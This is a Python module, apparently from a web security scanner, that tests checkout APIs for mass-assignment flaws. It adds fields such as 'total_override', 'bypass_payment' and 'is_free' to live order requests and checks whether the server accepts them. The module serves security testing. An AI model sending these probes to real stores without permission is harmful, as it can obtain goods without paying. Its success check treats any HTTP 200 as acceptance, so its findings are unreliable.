# -*- coding: utf-8 -*-
"""
Mass assignment price override detection.
Injects undocumented admin-like fields into JSON request bodies to test
whether the server honours unexpected price override parameters.
"""

import json
import re

SUCCESS_RE = re.compile(
    r"(order_id|order_number|confirmation|booking_ref|transaction_id|"
    r"payment_id|receipt|invoice_id|"
    r'"success"\s*:\s*true|"status"\s*:\s*"(ok|success|completed|paid|confirmed)"'
    r'|"paid"\s*:\s*true|"charged"\s*:\s*true)',
    re.IGNORECASE,
)
REJECT_RE = re.compile(
    r"(invalid|forbidden|not allowed|rejected|unrecognized|unknown field)",
    re.IGNORECASE,
)

PROBE_FIELDS = [
    # (field_name, probe_value, description)
    ("total_override",    0,     "Override final total to zero"),
    ("admin_price",       0,     "Admin-level price bypass"),
    ("price_override",    0,     "Direct price override field"),
    ("is_free",           True,  "Boolean free flag"),
    ("bypass_payment",    True,  "Payment bypass flag"),
    ("discount_override", 100,   "100% discount override"),
    ("staff_discount",    True,  "Staff/employee discount flag"),
    ("internal_price",    0,     "Internal/wholesale price"),
    ("base_cost",         0,     "Base cost override"),
    ("net_price",         0,     "Net price override"),
    ("custom_price",      0,     "Custom pricing field"),
    ("promo_price",       0,     "Promotional price override"),
    ("admin_discount",    100,   "Admin discount percentage"),
    ("unlocked_price",    0,     "Unlocked / special pricing"),
    ("override_amount",   0,     "Amount override field"),
    ("_price",            0,     "Hidden price field"),
    ("__price",           0,     "Double-underscore private price"),
]


def build_probe_body(original_body):
    """
    Inject all probe fields into a copy of the original JSON body.
    Returns the probed body string, or None if body is not valid JSON.
    """
    try:
        data = json.loads(original_body)
        probe = dict(data)
        for field, value, _ in PROBE_FIELDS:
            probe[field] = value
        return json.dumps(probe)
    except Exception:
        return None


def test_mass_assign(session, url, method, headers, body, timeout=15):
    """
    Send a single probe request with all override fields injected.
    Also tests individual fields one at a time for the most impactful ones.

    Returns list of finding dicts:
      {field, value, status, accepted(bool), detail}
    """
    findings = []

    # --- Bulk probe first ---
    probed_body = build_probe_body(body)
    if not probed_body:
        return findings

    try:
        resp = session.request(
            method=method.upper(),
            url=url,
            data=probed_body,
            headers=headers,
            timeout=timeout,
            allow_redirects=False,
        )
        rejected = resp.status_code in (400, 422) or bool(REJECT_RE.search(resp.text))
        succeeded = bool(SUCCESS_RE.search(resp.text)) or resp.status_code == 200

        if not rejected and succeeded:
            findings.append({
                "field": "bulk_probe",
                "value": "multiple override fields",
                "status": resp.status_code,
                "accepted": True,
                "detail": (
                    "Bulk mass assignment probe: injected %d override fields (%s, ...). "
                    "Server returned %d without rejection. "
                    "If any field was honoured, the order total may have been reduced to zero. "
                    "Follow up with individual field tests to identify which field(s) are trusted."
                    % (
                        len(PROBE_FIELDS),
                        ", ".join(f for f, _, _ in PROBE_FIELDS[:5]),
                        resp.status_code,
                    )
                ),
            })
    except Exception as e:
        return findings

    # --- Individual field tests for high-value probes ---
    high_value_fields = [
        ("total_override", 0),
        ("admin_price", 0),
        ("price_override", 0),
        ("is_free", True),
        ("bypass_payment", True),
    ]

    try:
        original_data = json.loads(body)
    except Exception:
        return findings

    for field, value in high_value_fields:
        probe = dict(original_data)
        probe[field] = value
        probe_body = json.dumps(probe)
        try:
            resp = session.request(
                method=method.upper(),
                url=url,
                data=probe_body,
                headers=headers,
                timeout=timeout,
                allow_redirects=False,
            )
            rejected = resp.status_code in (400, 422) or bool(REJECT_RE.search(resp.text))
            succeeded = bool(SUCCESS_RE.search(resp.text)) or resp.status_code == 200

            if not rejected and succeeded:
                findings.append({
                    "field": field,
                    "value": value,
                    "status": resp.status_code,
                    "accepted": True,
                    "detail": (
                        "Individual mass assignment: field '%s'=%s injected. "
                        "Server returned %d without rejecting the extra field. "
                        "This specific field may be trusted by the backend."
                        % (field, repr(value), resp.status_code)
                    ),
                })
        except Exception:
            pass

    return findings
